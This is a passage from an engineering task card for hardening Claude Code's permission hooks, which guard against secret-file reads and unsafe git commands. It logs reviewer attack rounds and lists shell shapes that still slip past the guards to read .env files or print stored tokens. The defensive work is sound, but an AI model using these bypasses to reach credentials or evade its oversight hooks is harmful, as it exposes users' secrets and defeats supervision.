     nothing else on disk may change. The test compares files; it does not use the lists of this card. A share of the lines
     hides a command in a variable that exists and reads it with any sign behind the name (`"$W[X]"`, `$W:s/a/$X/`),
     beside folders named `5` and `1` that hold a planted `git` and `.gitconfig`: with a name that is not set, zsh never
     runs the command, and the test stays blind.
  4. **Written lines,** at least one for each rule, the attack lines of all reads among them. None may pass.
- Tests 3 and 4 must first be seen failing: with each rule taken out of the check in turn, one of them must find the
  hole. A rule that only keeps the pattern small is named as such in the test.
- The two refusals run against real repositories: `main`, a feature branch, documentation only, nothing staged, a
  detached HEAD, a rebase, a folder behind a link. One test for each row of "What could slip through" pins its answer.
- Part B: every name against every way of reading it, live, because the guard and the settings rules gave different
  answers for `.env`. Then every ordinary-file case. Then replay the 72 hours of Bash commands, as Part A does: list
  every command that is newly refused and read each one. None may be a commit message, other prose, or a plain `cat *`
  in a folder with no listed file.
- B1 has no reader of its own, so the made-up lines are A1's test. One test pins each way that still gets through B1
  (Part B of "What could slip through").
- Every new check is also tested broken: a crash, unreadable input, and its limit reached.
- B3 also runs a normal day's work under the lock: git, `gh`, package tools, Docker, a headless browser, the test
  suites. In the 72 hours Claude ran about 202 `gh`, 142 Docker and 134 browser commands (text search).
  B3.0's report says for each lock: what broke, what happens when it cannot start, whether `.env.example` stays
  readable, what it does to writes and network, and whether it holds in bypass mode, in background sessions, for
  subagents and for `Monitor`. Claude Code's documentation says that `docker` commands fail inside its sandbox, and
  that `gh` can fail on macOS.
- All existing hook suites pass, with no assertion loosened. The known-gap assertions in
  `hooks/secret-command-guard.test.sh` that B1 closes are inverted, not deleted.
- **Stop rule:** a separate Opus reviewer attacks each part once it is built. Only those reviews count here, not the
  rounds on this plan. Part A has already fallen back twice: to look-ups and
  fetches (step A2 is parked), and then to one plain pattern. If a second round still finds a way through A1, its
  look-ups and fetches do not ship: every `-C` line keeps today's question, and only the refusals of A-R6 and A-R7
  ship, because they open nothing. If a second round still finds a way through Part B, it stops adding text checks and
  relies on the lock. B1 still ships then, with the checks that held, because A1 needs it (A-R5). If Mark drops the
  lock after B3.0, Part B stays at B1 and B2, and this card then says plainly that "never" is not met. In that case
  these stay open: a script that opens the file itself, and every way listed for Part B under "What could slip through".
- **Exception to the stop rule for A1 (Mark, 2026-12-27).** Round 2 found two ways to print a token stored in a remote's
  address, and none to change anything. By the rule the look-ups would not ship. Mark chose to repair the first
  (`@{push}`), to list the second (`fetch`) as a gap, and to ship. If a line that passes is later found to change a
  branch, a project file, a setting or a remote, the look-ups go, without a further exception. This does not count the
  cases listed on that day under "What could slip through", Part A, such as `fetch` in a mirror (Mark, 2026-12-27).
  The judge then found that `fetch -p` in a mirror deletes branches, which was not listed. Mark had `-p` and `--prune`
  ask, and kept the look-ups (2026-12-27).

## Toolchain

Bash 3.2.57 as shipped with macOS; zsh 5.9; `/usr/bin/python3` 3.9.6, standard library only; git 2.54.0; `gh` 2.96.0;
Claude Code 2.1.356 as of 2026-12-22 (Part B was measured on 2.1.354; it updates itself, so B3.0 records its own);
macOS 27.2.1 `sandbox-exec` (DEPRECATED, by its manual page). No new packages.

## Tasks

Order: B1, A1, B2, B3. B1 goes first because of A-R5.

**One card, four pull requests.** `branch` at the top names the branch of the part being built now, which is also what
`phase-guard` reads. Each part starts from an up-to-date `main` on its own branch, and its first commit sets that
field. When a part has merged, its pull request goes into this table. `phase` stays `implementation` until B3 has
merged, or Mark has dropped it. The one exception is the lock's contract after B3.0a, which goes back to `planning`
(B-R4).

| Part | Branch | Pull request |
|---|---|---|
| B1 | `feature/secret-names-and-command-check` | #136, merged 2026-12-25 |
| A1 | `feature/git-folder-lookups` | |
| B2 | `feature/secret-path-check` | |
| B3 | `feature/secret-read-lock` | |

- [x] 0 — Compliance and observability judges on this card (Opus high); fix findings; commit the card and its
  companion, so that there is a copy to go back to (documentation may go straight to `main`); Mark reads it;
  `gate confirmed`.
  - Mark typed `gate confirmed` on 2026-12-23. Compliance passed in round 9 (blob c4537484). The small corrections that
    both judges then asked for (search folders, filters, two sentences on gaps) came after that pass. Mark chose on
    2026-12-24 to skip another round on them. They were tested on the prototype only.
- [x] B1.1 — Shared secret-name list, tests first, with the test that compares it with `settings.json`
- [x] B1.2 — Settings rules, checked live with dummies, upper case included
  - Tried live 2026-12-24 on Claude Code 2.1.358 with the same rules, headless, in default and in bypass mode: of 43 reads
    with the Read tool only the 6 of ordinary files opened; without the new rules 34 did. Not tried: files under the home
    folder, `NotebookEdit`, interactive sessions.
- [x] B1.3 — `secret-command-guard`: redirects, variables, quoted text, wildcards, `cd`, git, recursive search. With
  the new `hooks/lib/secret_reads.py`, on the shared lexer, and `hooks/lib/secret_folder_search.py`; tests first,
  among them that a filter which names a folder, or differs in letter case, does not count as leaving the listed file
  out, and one row for each way that still gets through (Part B of "What could slip through")
  - Mark, 2026-12-24, on two spots where this card contradicts itself: (1) a template name inside a folder called `.env`
    (`.env/cloud.env.example`) is refused, because a match on a folder covers everything inside it; (2) folder searches
    look only for the names in the table, not for the older names such as `.zshrc` and `credentials.json`. Those
    stay protected only when a command names them, also in a redirect, a variable or program text.
  - 2026-12-24: the tests are written and read against this card; red until the two modules exist (shell suite 250 passed,
    47 failed). The code comes next, in a commit of its own.
  - 2026-12-24: the code is in and the suites pass (reads 191, folder search 157, names 565, shell 295). Not yet attacked
    by the reviewer or replayed. Where this card left room, the code refuses: two `!` globs in one `rg` both do not
    count; an unclear filter is refused even over a folder with no listed file; a `cd` into a folder that is not on disk
    counts as unknown. It does not look at the target of an output redirection.
  - 2026-12-24, reviewer round 1 (Opus xhigh, on f2217bd): "ship after named fixes". It counts as round 1 of the stop rule.
    Open, each reproduced on dummies: braces and `${X:-.env}` as a file word; `"$(pwd)"/.env*`; words behind a backtick
    substitution; a `find` filter behind the first `-exec`; a here-string fed to a shell; `..` behind a link;
    `/usr/bin/time` in front of a search; a crash on about 1,100 nested `-exec find`; 3 s on 20,000 commas in one brace.
    50 of its 68 mutations left all suites green, so the tests get more rows first.
  - Replay of the 8,105 commands on f2217bd: 72 newly refused. 2 would read a listed file, 33 are refused by the rules here,
    7 are not meant to be (6 prose in a Python heredoc, 1 `gh --jq`), 30 cannot be judged because the path is gone.
  - Mark, 2026-12-24, on four rules, all changes to B-R2: (1) close the gaps, and also refuse a plain `grep` without `-r` that is
    given a folder holding a listed file (one level deep), because Claude's own `grep` reads the folder, hidden files too;
    (2) follow `$HOME` and a variable the same line sets to a plain value when a search or wildcard names its folder;
    (3) `rg` that reads a pipe, and `rg --files`, pass; (4) prose in a Python heredoc, and a backticked name in a commit
    message, stay refused.
  - 2026-12-25, how the tests read those four, where the wording left room: a plain `grep` on a word the text does not make
    clear (`grep KEY "$F"`) passes; a variable counts only when the line sets it once, to plain text, in a step of its own
    before the use, and a `cd "$W"` in front of the search is followed too; `x | rg KEY <folder>` and `x || rg KEY` stay
    refused.
  - 2026-12-25: the rows for review round 1 and the four rules are written, red until the code follows (reads 281 passed, 60
    failed; folder search 232 passed, 75 failed; shell 295 passed). The test helper reports that 42 of the 50 mutations that
    survived round 1 now turn a row red. Rule (1) is for the word `grep` only: `egrep`, `fgrep` and `/usr/bin/grep`
    answer "Is a directory" (measured). `grep -d recurse` counts as `grep -r`.
  - 2026-12-25: the code for review round 1 and the four rules is in; all four suites pass (reads 341, folder search 307,
    names 565, shell 295). The slow and crashing inputs of round 1 now take under 0.7 s each. Not yet seen by a reviewer,
    and not replayed. Where the card left room, the code does this: braces have one size budget for the whole line, and
    past it a search, or a word that could hold a listed name, is refused; more than 64 `-exec` commands in one `find` are
    refused; `find -exec` of `rm`, `rmdir`, `unlink`, `chmod`, `chown`, `chgrp`, `ls`, `du`, `stat` or `touch` counts as no
    read; no variable is learned inside `{ }`, backticks, an `if` or a loop, or on a line with `eval` or `source`.
  - Reported by the code helper as still getting through, for the gap list (B1.4): `grep {KEY,app.secret}`;
    a search inside backticks (`` echo `grep -rn KEY proj` ``); `ls | rg KEY <&-`.
  - 2026-12-25, reviewer round 2 (Opus xhigh, on 87c9933): it still finds ways through, so the stop rule applies and no text
    check is added from here on. Four things that 87c9933 itself broke are repaired: a wildcard whose unclear path holds
    `env` or `secret` in an earlier part (`"$PWD"/env/*`); `rg --files --json`; a variable followed by `:` or `[` (`$W:h`);
    no size limit on filled-in values. The ways that were open before go on the gap list (B1.4), with test rows.
  - 2026-12-25, second replay (a helper's numbers, on 87c9933): 53 of the 8,105 newly refused, 72 before. 2 would read a
    listed file, 20 are harmless but refused by the rules, 1 is not intended (`ls tests/$f.test.ts*`), 30 cannot be judged.
    Nothing that `main` refuses passes. Repaired with the rest: that one; a lone quoted `$(` that turned the rest of the
    line into program text; and the message for `git grep --untracked`, which advised an exclude that does not work there.
  - 2026-12-25: the rows for these are written, red until the code follows (reads 420 passed, 9 failed; folder search 349
    passed, 8 failed). The other added rows pin gaps and behaviour that the reviewer's mutations showed untested.
  - 2026-12-25: the repairs are in and all four suites pass (reads 429, or 432 with three more gap rows, folder search 357, names 565, shell 295). They were
    checked by the main session and by comparing with 87c9933; there was no third review round. A variable directly in front
    of a dot no longer makes a dot name, so `cat $X.e*` passes, and reads a dot file when `X` is empty.
  - 2026-12-25, observability judge (Opus xhigh, on 560f9fe): nothing fails, low risk. It found one more shape that 1df25b8
    let through and 87c9933 had refused: a quoted `(` or backtick in a later word hides the closing one. That is repaired,
    test first, and so is the message for an unclear folder, which now says first to write the folder out. All four suites
    pass after it (reads 435 with one more row, folder search 358, names 565, shell 295), and the replay stays at 52.
  - 2026-12-25, second observability judge (Opus xhigh, on 2e94e10): nothing fails, low risk. Two points, both reproduced and
    left as they are by the stop rule. (1) The repair of the lone quoted `$(` holds only while no later word has a `)`:
    `grep -n '$(' run.sh; git commit -m "fix(hooks): do not read .env files"` is refused, and `main` passes it. Run the
    two steps as separate commands. (2) A quoted `(` in front of the name inside `"$(...)"` gets through; it is on the gap list
    now. Each has a test row. The code repair of this round is in 2e94e10, whose message names only a test row.
  - Before B2 starts: carry the four rules of 2026-12-24 into B-R2, which still has the older text. The same goes for the
    advice in "Contract, Part B" on an unclear folder: the guard now says first to write the folder out.
- [x] B1.4 — Update its card, `rules/gates.md` and the hooks guide
- [x] B1.5 — Replay for Part B; ADR. It amends ADR 0039 and reverses a boundary recorded there: a listed path in the
  middle of quoted program text, such as `bash -c "cat p/.env | head"`, is refused from now on
  - 2026-12-25, on the repaired code: 52 of the 8,105 are newly refused against `main` (53 on 87c9933; the one that is gone
    is `ls tests/$f.test.ts*`). Nothing `main` refuses passes, and nothing crashed. ADR 0060.
- [x] A1.1 — `git_folder_check.py`: the pattern and the lists of A-R2 to A-R4, tests first (sweep, made-up lines,
  written lines)
  - 2026-12-26, tests written before the code. Against the card's prototype all but 4 checks hold; there the tests follow
    the card: `X=1 >/dev/null` and `X=1 2>&1` ask, `config --get merge.my_driver.name` passes. The card is silent on empty
    input; the tests want no `pass` for it.
  - Editing a `.tsv` or one of the `_live`, `_rig` and `_fuzz` files does not make the suite's marker stale: run it again.
  - 2026-12-26, the code is in, not yet called by `git-guard.sh`. The suite passes (2441). Full size with real git: 99,190
    runs of the listed forms and 20,000 made-up lines (4,037 passed, seed 7); none changed anything but what `fetch`
    brings. Not yet seen by a reviewer. An empty `$()` asks, like an empty line; the card is silent on it.
  - Two points found while building, both open, so the box stays open:
    (1) `git -C '~/x' diff a b` with the `~` in quotes: the shell leaves such a `~` as it is, but the check looks at the
    home folder. A-R2 wants the folder git really uses, so a quoted `~` has to ask there. Test first.
    (2) A-R4 lets `sed -n 1p "$S" a.js` pass, so a variable can hold `-i`. With the `sed` of macOS that is only a file name
    and nothing changes (tried in bash and zsh); GNU `sed`, which is not installed here, is documented to take options there.
    Refusing `$` in a `sed` step, as for `gh`, would make 10 more of the 1,883 `git -C` commands ask that pass now, out
    of 4,258 in session logs touched in the last 14 days. Mark, 2026-12-26: yes, refuse it. A-R4 says so now; the code
    does not yet. Test first, in a step of its own.
    2026-12-26: its rows are written. Ten are red until the code follows; the module's written rows give 2458 passed and
    34 failed, `git-guard.test.sh` 664 and 222.
  - 2026-12-26, both points are built with A1.2: a quoted `~` asks for a `diff` with two names, and so does a `$` in `sed`.
- [x] A1.2 — The two main-branch fixes (A-R6, A-R7) and the call in `git-guard.sh`, tests first; among them that
  `cd <link>/.. && git commit` is refused, and that every listed gap keeps today's answer
  - 2026-12-26, tests written, red until the code follows: `git-guard.test.sh`, which now also runs the new
    `git-guard-folders.test.py`, 663 passed and 222 failed; the module's written rows 2453 and 24. Against a trial version
    outside the repository: 885 and 2477 passed, none failed.
  - 49 older assertions fitted today's answers and not this card. 36 look-ups that will pass got another probe line; 12
    expect a refusal now, with new rows for what they also proved about quiet mode; one limit went from 14 to 16 s,
    because this check's 10 s now come before quiet mode's 3 s.
  - How the tests read the card where it is silent or says two things: a forced push is refused with `-C "$W"` and
    `-C .` too (A-R7, not the gap table's "asks"); quiet mode does not silence the question that the check is broken;
    `cd <main> && git push --force-with-lease` is refused, because the guard runs again there, while the `-C` form asks.
  - 2026-12-26, the code is in. Module suite 2501 passed, `git-guard.test.sh` 886, `git-guard-quiet.test.sh` 219, none
    failed; the runs with real git again changed nothing but what `fetch` brings. Not yet seen by a reviewer.
  - Only exit 2 of the second run counts as a refusal; any other failure of it means the check is broken. At 10 seconds
    the check ends its own child processes too. When `ps` could not be started, the limit was once swallowed and the
    answer was `same`; repaired, tried by hand, no test holds it yet.
  - 2026-12-26, reviewer round 1 (Opus xhigh, on 96439644): "ship after fixes 1 and 2". It counts as round 1 of the stop
    rule. No line that passes changed a branch, a project file, a setting or a remote. Two kinds did more than read and
    print: `gh` with `--jq env`, and formats that start `gpg` or print a stored token. Mark: both ask. A-R2 and A-R4 say so
    now; none of the 828 passing commands of the replay sets is hit. Its other ways round are in the gap table.
  - To do, tests first: those two rules; a row for each rule that could be taken out unseen (above all: a second run that
    ends with neither 0 nor 2 means "broken"); rows for the new gaps. In the code: the plain signal for the 10 seconds
    instead of ending the child processes, and the dead parts go.
  - 2026-12-26, those tests are written. The module suite gives 2528 passed and 21 failed, all 21 for the two new rules;
    `git-guard.test.sh` 918 passed, none failed. Both rules look at the word without its quotes. As written, a harmless
    `gh issue list --search environment` asks too.
  - 2026-12-26, the code for round 1 is in: the two rules, the plain signal, and the dead parts are gone. At 10 seconds the
    check now ends only itself, as the contract says. Module suite 2549 passed, `git-guard.test.sh` 918,
    `git-guard-quiet.test.sh` 219, none failed. Full size with real git: 99,190 runs of the listed forms and 20,000 made-up
    lines (4,150 passed, seed 26); none changed anything but what `fetch` brings. Reviewer round 2 is still to come.
  - 2026-12-27, reviewer round 2 (Opus xhigh, on e828ed8d). It found no line that newly passes and changes something. Two
    ways to print a stored token: see the exception behind the stop rule. One way round the refusals, older than this
    card: a project file named `types.py`, `json.py` or one of eight more switches the guard off. The main session ran
    that one and `@{push}` again and saw the same, `@{push}` only with `push.default` set to `current`.
  - To do, tests first: `@{push}` asks; `-I` on every Python call of `git-guard.sh`; a reader that fails refuses; the
    10 seconds also hold when the caller blocks the signal; a row for `:` in a remote name; rows for the new gaps.
  - `secret-command-guard`, `merge-guard` and other hooks have the same Python calls without `-I`. Mark: repair them right
    after this part, in a change of its own. On 2026-12-27 he added two repairs in `git-guard` to that change:
    `core.fsmonitor` off for the second run, and joined force options such as `git push -uf`.
  - 2026-12-27, those tests are written, red until the code follows: module suite 2563 passed and 24 failed,
    `git-guard.test.sh` 949 and 44, all for the new behaviour; `git-guard-quiet.test.sh` 219, none failed. As written, a
    search such as `git grep '@{push}'` asks too, and a line with half a surrogate pair is refused whatever it does.
  - No row pins the `core.fsmonitor` gap. A payload that is not valid UTF-8 is let through, as today; Claude Code
    is not known to send one.
  - 2026-12-27, the code for round 2 is in: `-I` on every Python call, a reader that fails refuses, `@{push}` asks, and a
    blocked signal no longer stops the 10 seconds. Module suite 2587 passed, `git-guard.test.sh` 993,
    `git-guard-quiet.test.sh` 219, none failed. Full size with real git: 99,190
    runs of the listed forms and 20,000 made-up lines (4,126 passed, seed 33); none changed anything but what `fetch`
    brings. Of the other hook suites four fail, and the same four fail on `main` (be7921e): `install-layer2`,
    `reference-transaction`, `write-test-marker`, and `switch_status`, whose failing cases differ from run to run.
  - 2026-12-28, tests written for `-p` and `--prune` behind `fetch`, red until the code follows: module suite 2588 passed
    and 10 failed, `git-guard.test.sh` 993 and 2, all for this rule.
  - 2026-12-28, the code is in: `-p` and `--prune` ask. Module suite 2598 passed, `git-guard.test.sh` 995,
    `git-guard-quiet.test.sh` 219, none failed. Full size with real git: 97,972 runs of the listed forms and 20,000 made-up
    lines (4,134 passed, seed 41); none changed anything but what `fetch` brings. Those runs have no mirror among their
    repositories, so they cannot see such a deletion: the written rows hold this rule.
  - The replay (a helper's numbers) stands under "Evidence, Part A".
- [x] A1.3 — Replay; ADR (amends ADR 0051; says why one pattern, and why the rest stays open); guide and rules text,
  among it that Claude writes the folder variable in quotes: `git -C "$W"`
  - 2026-12-27: ADR 0061, `rules/gates.md`, the catalog and the guide built from it. The replay ran on 96439644 and was
    not run again; the rules added since only make more lines ask. Of 8,850 `git -C` commands in session logs touched in
    the last 14 days, 3 hold `@{push}`.
- [ ] A1.4 — Merge, then a few clean days: Mark reviews what passed and what asked
- [ ] B2.1 — Check for non-Bash tools, tests first; add to the launcher, catalog and switch rules (`timer`); take the
  list of tools without a path or command field from the installed version
- [ ] B2.2 — ADR: a check on every non-Bash tool, and why it refuses when it breaks; guide and rules text
- [ ] B3.0 — Measure Claude Code's sandbox against `sandbox-exec` on dummies and on ordinary work, with the full lock
  and no app exceptions; report to Mark
- [ ] B3.0a — Mark chooses the lock, or drops or reworks B3. A chosen lock gets its contract here first: back to
  `planning`, both judges, a new `gate confirmed` (B-R4)
- [ ] B3.1 — Turn on the chosen lock, tests first; ADR; add its list to the drift test; take the folder search out of
  the B1 command check (B2's `Grep` check keeps it)

## Not verified

- Whether Claude Code's sandbox can limit only secret reads while leaving writes and network as they are now.
- Whether it applies in bypass-permissions mode and in background sessions. The sandbox reference page (read
  2026-12-21) describes both, but neither was tried here. B3.0 tries them.
- Whether `sandbox.filesystem.allowRead` can open `.env.example` again under a `Read` rule for `.env.*`. B3.0 tests
  it.
- Whether new `Read(//**/*.secret)` rules match as expected, upper case included. The syntax suggests so; B1.2 tests
  it. (Answered: B1.2 is done, see there.)
- Whether settings rules reach MCP tools. The permissions page speaks only of Claude's built-in file tools. B2 does
  not rely on it.
- How often the folder search will refuse ordinary work. B1.5's replay counts it. (Answered: B1.5 is done, see there.)
- Whether the pattern (A-R1) holds for other shells than bash 3.2.57 and zsh 5.9. Only those two were tried, zsh also
  with the options Claude's shell has here.
- Whether the programs of A-R4 stay readers. In Claude's shell `grep` is a function of Claude Code; on 2.1.356 it
  hands options that would start a program or write a file to the system's `grep`, which refuses them.
